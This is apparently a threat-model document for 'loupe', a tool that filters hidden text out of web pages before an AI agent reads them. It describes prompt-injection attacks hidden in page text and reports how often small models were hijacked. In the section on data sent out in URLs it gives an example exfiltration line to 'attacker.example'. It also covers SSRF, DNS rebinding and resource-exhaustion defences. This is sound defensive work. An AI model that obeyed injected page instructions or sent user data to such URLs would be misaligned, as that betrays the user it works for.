# Threat model

loupe stands between an AI agent and the web pages it reads. The attacker it's built against is a page: whoever wrote it, or whoever got text into it through a comment or a review, and wants the agent to do something the person it works for didn't ask. This page says what loupe does about that and what it leaves to you, with the reason for each. A way around one of the defences below is a security bug, except a way of hiding text that the checks miss, which is an ordinary one. [SECURITY.md](../SECURITY.md) says how to report each.

## Who loupe trusts

The person who runs loupe is trusted, and so is every option they start it with. loupe also trusts this machine and the Python packages it runs on. On the Bright Data backend, it trusts Bright Data to return the page it fetched. Under `loupe mcp --upstream`, the server it starts is trusted as far as the person who named it: loupe runs that command with its own environment, credentials included. What that server sends back is trusted no more than a page.

The agent is trusted less. Its tool calls come from a model that a page read earlier may already have steered, so `loupe mcp` checks every argument a call gives and lets none of them change what the server was started with. A page, and everything it links to or a site sends back, is trusted with nothing.

## What loupe defends against

### Hidden text reaching the model

This is what loupe is for. Both scans look for text a person can't see that a model would still read: text hidden by CSS or by attributes, comments, labels such as `alt` and `aria-label`, meta tags, text in characters that draw nothing, and the rest [how-it-works.md](how-it-works.md#what-the-markup-scan-checks) lists. `loupe mcp`'s `fetch_page` takes what it finds out of the markdown in strip mode, its default, and block mode withholds a page whose hidden text reads like an instruction. Read raw, the six hidden instructions on the canary pages that reach the markdown hijacked Qwen3 4B in 112 of 120 answers. Through `fetch_page` it obeyed none of them, and given tools to send email and write files, which do nothing, it acted on 320 of 360 hidden requests raw and none of 360 through loupe ([hijack-rates.md](hijack-rates.md#an-agent-that-can-act)).

The person who starts `loupe mcp` can choose `--strip instructions`, which takes out only the hidden text worded like an instruction and leaves in what the phrase list doesn't catch, such as a hidden review. A tool call can't choose it, and the server reads no settings file it isn't given, so neither a page nor a project's own files can talk it into taking out less. Under `--upstream`, loupe checks each text the other server returns the same way, from its markup alone, and drops structured content, which would carry the page's text past it. Markdown from that server is read as a CommonMark reader with tables reads it, so markup can't pass for code, and markdown holding hidden text that strip can't find is withheld rather than passed on.

The rendered checks run in an isolated JavaScript world, so a page's scripts can't patch the browser functions they use and make hidden text look visible.

What loupe writes itself carries none of the page's hidden text. `fetch_page`'s header sits between markers that say it's loupe's note and not part of the page. `scan_page` describes each finding without its text, and reports an element name the page made up as a custom element, since a name can spell out an instruction too. An error gives loupe's own reason for a failed fetch, because a site's error page can say anything. `--quote-hidden-text` turns quoting on, for when a person is the one reading the report.

### A page reaching this machine or its network

An agent can be sent to any URL, by the person or by a page, and a URL can name this machine (`http://127.0.0.1:8080/admin`) or a cloud provider's metadata address. loupe fetches public addresses only, from the command line, the Python API and `loupe mcp` alike. It resolves each host, refuses it unless every address is public, and connects to an address that passed, so a name that answers with a public address for the check and a private one a moment later (DNS rebinding) gets nowhere. Redirects, stylesheets and the pages a sitemap lists are checked the same way, and an IPv6 address that carries an IPv4 one, as NAT64's do, is judged by the IPv4 address inside it. Nothing in an upstream tool's result, or in HTML given to `scan_html`, is fetched. Each fetch trusts the CA bundle that `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE` or `SSL_CERT_FILE` names, if one does.

Whoever runs `loupe mcp` can narrow that further with `--allow-domain` and `--deny-domain`, which hold for the page a call names, every redirect the local backend follows, and the page each `--upstream` call names. They don't reach what a rendered page loads itself, or the redirects Bright Data follows.

The command line and the Python API use a proxy that `HTTPS_PROXY`, `HTTP_PROXY` or `ALL_PROXY` names, except for the hosts `NO_PROXY` exempts. They still resolve each host themselves and refuse a private address before the proxy hears of it, but the proxy then looks the name up again, so for those requests the check is best effort: a name that answers differently the second time reaches whatever the proxy can reach. The guard in a rendered scan sends Chromium's requests on to the proxy the same way, and refuses a proxy that isn't plain `http://`. `loupe mcp` never uses a proxy, so its check holds against DNS rebinding.

In a rendered scan, every request Chromium makes for the page goes through a proxy on this machine that applies the same check, and WebRTC is kept from sending UDP around it. `--allow-private-addresses`, or `allow_private=True` in Python, turns all of this off, for your own site served on this machine or a network you trust. A program that turns it off and hands loupe URLs from a model or a page has to check the address itself.

### Pages and calls that try to use up the machine

A fetch on the local backend gives up after 10 seconds connecting, 30 seconds without data or about 60 seconds in all, follows at most 5 redirects and stops reading at 10 MB, or 2 MB for a stylesheet. The size counts what a compressed page expands to. loupe asks for gzip or deflate only and refuses a body sent any other way: Brotli and zstd decode through libraries loupe doesn't pin, and a stack of codings multiplies how far a small body grows. It needs urllib3 2.6 or later, the first release to decompress a chunk at a time (CVE-2025-66471). On urllib3 2.8, a gzip body that expands to 300 MB is refused once 10 MB of it has arrived. Bright Data's answers are read the same way, with the same 10 MB limit, and each must arrive within its request's two timeouts together: 100 seconds for a page's HTML, 55 for its markdown.

`loupe mcp` adds limits of its own. It obeys robots.txt and waits out a site's crawl delay up to 30 seconds, fetches one page at a time and cuts the markdown to 60,000 characters. Strip mode stops, and withholds the page, after five rounds of taking text out or 50 million word comparisons, so a page built to make the search slow costs a bounded amount of work. The markup scan's stylesheet check gets a million selector matches a page and 10 seconds of matching, after which a browser has to judge the rest, so a stylesheet built to be slow to match is bounded too. A selector nested more than 32 brackets deep isn't read.

A URL longer than 8000 characters is refused before any request, wherever it comes in, and the refusal gives its length without repeating it. RFC 9110 asks every site to handle URLs of 8000 octets, so no page anyone links to should need more.

A rendered scan runs in a process of its own, stopped with its browser after 300 seconds, since a page whose script never yields stops the browser answering anything else. Markdown from an upstream server longer than 2,000,000 characters is withheld, because the reader loupe uses keeps an object for each piece of a page. Every pattern loupe matches against page text reads it once, however its characters fall, and `tests/test_regex_worst_cases.py` times each on the input that used to be slowest. A markup scan stops at the first element past 200,000, or nested inside more than 512 others, or once it has run 30 seconds, and reports the page as too large to judge, so 10 MB of nothing but tags, the most a page can be, takes 183 MB where it took 2.2 GB.

A rendered scan holds the page to limits of its own. The page the browser built may have no more elements than a markup scan judges, its shadow roots' included: loupe counts them where the page's scripts can't reach, once the page settles and after each scroll step, and reports the page as too large to judge past 200,000. The HTML the browser fetches itself is held to the fetch's 10 MB. Local Chromium gives a page's scripts 1,024 MB of V8's heap, under a third of its own default, and a page that needs more crashes its tab, which loupe reports. Memory outside that heap, such as an ArrayBuffer's, isn't counted there, so loupe also adds up the memory of the render's processes every half second, its own renderer process, Chromium's and the Playwright driver's, and stops them all past 4,096 MB. It counts what each holds in memory and in swap on Linux, and each one's physical footprint on macOS, which counts memory the system compressed, so a page can't hide what it holds by making it easy to compress. Read that way on an Apple M5, a blank page's render held 185 MB, and the largest of 92 public pages saved in December 865 MB at most. What each system lets loupe enforce:

| Limit | Linux | macOS | Windows | Bright Data's Browser API |
| --- | --- | --- | --- | --- |
| 200,000 elements in the page the browser built | Yes | Yes | Yes | Yes |
| 10 MB of HTML the browser fetches itself | Yes | Yes | Yes | Yes |
| 300 seconds a render, then its processes stop | Yes | Yes | Yes | Yes, loupe's own |
| 1,024 MB of V8 heap for a page's scripts | Yes | Yes | Yes | No: loupe doesn't start that browser |
| 4,096 MB of memory across a render's processes | Yes, memory and swap, from `/proc` | Yes, physical footprint, from `proc_pid_rusage` | No: loupe doesn't read it there | loupe's own processes only |

loupe checks each of these itself, and none is a limit the operating system enforces. A limit on address space can't be one, since each Chromium renderer reserves about 1.9 TB of it, measured on macOS, and uses a sliver. On Linux, a cgroup's memory limit is one, and covers every process under it: run loupe with `docker run --memory 4g`, as [docker.md](docker.md) describes running it, or under `systemd-run --user --scope -p MemoryMax=4G`. On Windows a job object can cap a process tree's memory, and loupe doesn't create one.

### Input loupe doesn't read

loupe fetches http and https URLs that have a host. It refuses one with a space or a control character in it, which most often means two URLs ran together. It reads a page served as `text/html`, as `application/xhtml+xml` or without a type, and refuses any other type: its checks know how HTML hides text, so a clean verdict on a feed or a PDF would say nothing.

`fetch_page` and `scan_page` take `url` and `render`, `scan_html` takes `html` and `url`, and each refuses a call that gives any other argument. The MCP SDK would drop it unread, and an agent that asked for the page unstripped would take the answer for a yes. `render` takes a boolean, or one of the spellings pydantic reads as one, such as `"yes"` or `0`, and refuses anything else. A refusal names each argument and what it should be, in loupe's own words, and doesn't repeat what the call gave, since a value cut short could carry part of a secret from a URL with nothing to show it was one.

### A pull request that runs the Action

loupe's GitHub Action takes its inputs from the workflow file, and a pull request can change that file and the checkout the job reads, so what an input names is trusted no more than a page. The `baseline` input is read only if it's a regular file of 64 MiB or less, opened without waiting, so a pull request that makes it a named pipe, or a link to `/dev/zero`, fails the step at once instead of holding the runner until it times out or runs out of memory. A sitemap is parsed with its document type refused where it starts, in any encoding, so no entity in it expands, and loupe scans only the pages it lists on its own host, one at a time, up to `sitemap-limit`.

### The browser extension

The extension runs loupe's checks on the page a person has open when they click it, with the `activeTab` and `scripting` permissions alone, so it reads no other page. Its checks run in the extension's isolated world, where the page's scripts can't patch what they call: a test runs a page that redefines those functions and sets the extension's names in its own world, sends it messages and makes an element named like its outlines, and the extension still finds the page's hidden text, calls nothing the page set and leaves that element alone. The popup checks the result before showing or saving any of it and refuses one that doesn't hold together, shows the page's text as text, and runs under a Content-Security-Policy of `default-src 'none'` that allows only its own scripts, stylesheet and images, so nothing in a result can make it run code or connect anywhere. The extension reports and outlines what it finds and takes nothing out, so an agent reading the page in that browser reads it as the page wrote it.

### Text aimed at the person reading the output

Page text in the terminal summary has its control and direction-changing characters shown as escapes, so a page can't send an escape sequence to your terminal or reorder what it shows. `loupe report` escapes all page text into HTML and sets a Content-Security-Policy that allows no scripts and no style but its own. `loupe log dashboard` does the same with every URL and name in an audit log, which an agent or a page chose. The Markdown job summary writes each URL as code, with its backticks and backslashes as URL escapes, so a URL from a sitemap can't add markup to it. No output is written through a symbolic link at the path it's given. loupe never prints the Bright Data token or the Browser API endpoint, nor writes either to a log or a file, and an error that would include the endpoint shows a placeholder. `loupe log export` puts a `'` before a CSV cell starting with `=`, `+`, `-`, `@`, a tab or a carriage return, since a logged URL is whatever the agent asked for, and a spreadsheet would run such a cell as a formula.

### An audit log that leaks or misses a call

The audit log records what loupe found and did on each call. Of what the page wrote, it keeps only the URL, with its secrets replaced as below. It's created readable by its owner only, and rotated before a line would take it past 100 MB, with five old logs kept, so an agent in a loop can't fill the disk with it. A call whose line can't be written fails, and so does one whose log can't be rotated, so the agent never gets a page the log doesn't show. A server whose log was moved or deleted under it opens a new one at the same path before its next line.

Each line is chained to the one before by that line's SHA-256, across rotation and every server sharing the log, so `loupe log verify` names each line changed, deleted, moved or added after loupe wrote it. The chain can't show lines cut from the end of the log, and whoever can write the log can rewrite every line after the one they change. `verify` prints the last line's hash: kept where this machine can't change it and given to `--head` next time, it shows the log still holds that line, which also catches a log written anew from the start ([mcp.md](mcp.md)).

### Secrets in URLs

A URL can carry a secret: a user name and password before the host, or a token, key or signature in a parameter, as signed links and OAuth callbacks do. Everything loupe prints, saves or logs replaces them with `REDACTED`: the text, JSON, SARIF and HTML reports, the markdown summary, `loupe report`'s page, the baseline, the audit log and what `loupe log` makes of it (the summary, the CSV and JSON export and the dashboard), and every error and note, including the MCP tools' errors and the note at the top of each tool's answer. A parameter counts as a secret when its name, split into words, has one such as `token`, `key`, `sig`, `auth`, `session`, `secret` or `password`, or runs one into another, as `access_token`, `PHPSESSID` and `authkey` do, in the query, the fragment, or after a semicolon in the path. Its name stays, so `?token=REDACTED` says what was there. `loupe log` replaces them again as it reads, so a log written before 0.13.0 gives none away either. URLs in a page's hidden text are treated the same way, since a report may be shared where the page wasn't.

What loupe hands an agent as the page itself, the markdown `fetch_page` returns, and what the Python API returns as the page's text and hidden text, keeps its URLs as written, so its links still work. A secret written into a path segment of its own, as some webhook URLs have it, isn't recognised: give such a URL to loupe only where its outputs stay with you.

### A release built from something else

loupe's releases are built by its release and image workflows alone, only when a release is published, and only from a commit on `main`. PyPI trusts the release workflow through OpenID Connect, so there's no publishing token to steal, and each file and image is signed by the workflow that built it, which [verifying-releases.md](verifying-releases.md) shows how to check. Each release also carries a signed CycloneDX SBOM of the wheel and of each package the Action's lock pins, and the wheel is reproducible: the release workflow builds it twice, from two copies of the checkout with different file times, and stops unless the two match byte for byte, and verifying-releases.md shows how to build it from the tag and compare it with PyPI's. The workflows pin every action by commit and install every tool from a lock checked by hash, and CI checks them with zizmor, the history with gitleaks, the locks with pip-audit and by compiling each again to see it pins what its command does, and the images with Trivy. The rest rests on repository settings that only its owner can change, which [releasing.md](releasing.md#settings-that-protect-releases) lists and which are in place: a ruleset that keeps release tags from being moved or deleted, a reviewer's approval before the `pypi` environment publishes, and Dependabot security updates.

## What loupe doesn't defend against

### Instructions people can see

loupe takes out text a reader can't see. An instruction printed on the page is the same for the person and the agent, and telling a real one from an article about instructions takes more than a list of phrases. Through `fetch_page`, Qwen3 4B obeyed the printed canary in 17 of 20 answers. Resisting that is up to the agent and whoever built it.

### Hiding loupe's checks miss

Some ways of hiding text get past both scans: text under a picture or under a fixed or sticky element, text coloured like an image or a gradient behind it, variation selectors that carry bytes after an emoji, and a web font that draws different letters from the characters a model reads. Without rendering, loupe misses more, such as text a script hides. [mcp.md](mcp.md#what-strip-cant-promise) and [hijack-rates.md](hijack-rates.md#what-loupe-does-not-stop) keep the list. SECURITY.md counts these as bugs in the checks, for the hidden-text issue form.

### A copy loupe didn't fetch

loupe's verdict covers its own copy of the page. If the agent fetches the page some other way, or the site serves another visitor something else, that copy wasn't checked.

### Data an agent sends out in a URL

A page that steers an agent can tell it to fetch `https://attacker.example/?notes=` followed by whatever the agent has read, and `loupe mcp` fetches any public URL it's given. The length cap limits what one call carries, but not how many calls an agent makes. Telling such a call from one the person wanted means knowing what the person asked for, which loupe doesn't. That check belongs to the agent's host, which can limit the sites a tool may reach. When the instruction is hidden, loupe takes it out: on the harness's exfiltrate canary, Llama 3.2 3B sent its user's request to the page's server in 67 of 92 raw trials that finished and in none of 100 through loupe. When the page prints it, it sent the request 16 times in 20 through loupe, which leaves visible text alone.

### Chromium running a hostile page

A rendered scan runs the page's scripts in Chromium. loupe starts local Chromium in its sandbox, so a page that exploited a bug in Chromium's renderer would be held in a process that can't read your files or start programs. Some systems can't give Chromium a sandbox. It won't start one for root, and on Linux it needs unprivileged user namespaces, which Ubuntu 23.10 and later restrict through AppArmor. There loupe starts Chromium without the sandbox, and a page that exploited such a bug would run with your account's rights. Each page rendered that way says so in its notes, and the command line and `loupe mcp` say so once on stderr. To let the sandbox start, run loupe as an ordinary user, on a system that lets Chromium make its namespaces; Chromium's [guide to AppArmor's restrictions](https://chromium.googlesource.com/chromium/src/+/main/docs/security/apparmor-userns-restrictions.md) says how on Ubuntu. Keep Chromium current with `playwright install chromium`. Where that isn't enough, run loupe in a container, as [docker.md](docker.md) describes: with `--read-only --tmpfs /tmp --cap-drop ALL --security-opt no-new-privileges` and the seccomp profile it gives, Chromium's sandbox starts inside it, and CI runs both images that way and checks from inside that the container holds no capability, can't gain privileges and can write only to `/tmp`. Or start the server with `loupe mcp --scan markup`, which never starts Chromium and so gives up the rendered checks. A rendered scan through Bright Data's Browser API runs the page on Bright Data's machines, in whatever sandbox they give it.

### Calls that keep coming

`loupe mcp` answers one page at a time, and takes at most 8 calls at once, those waiting included, or as many as `--calls-at-once` says, refusing the rest at once. So an agent can't pile up calls that each hold memory, but it can still make them one after another: an agent caught in a loop keeps fetching until something else stops it. Each site still gets its robots.txt obeyed and its crawl delay waited out. Under `--upstream`, loupe sends the other server at most 60 calls a minute and answers a repeated call from its cache, so a looping agent can't spend more of that server's calls than that, though it can still keep itself busy.

### Everything outside loupe

A compromised machine, or a poisoned package among loupe's dependencies, can do anything loupe can, and loupe doesn't try to guard against either. Nor does it decide what the model does with the text it's handed. Pinning by hash and the weekly audit catch a known vulnerability in a dependency, not a release its maintainer was tricked into publishing.
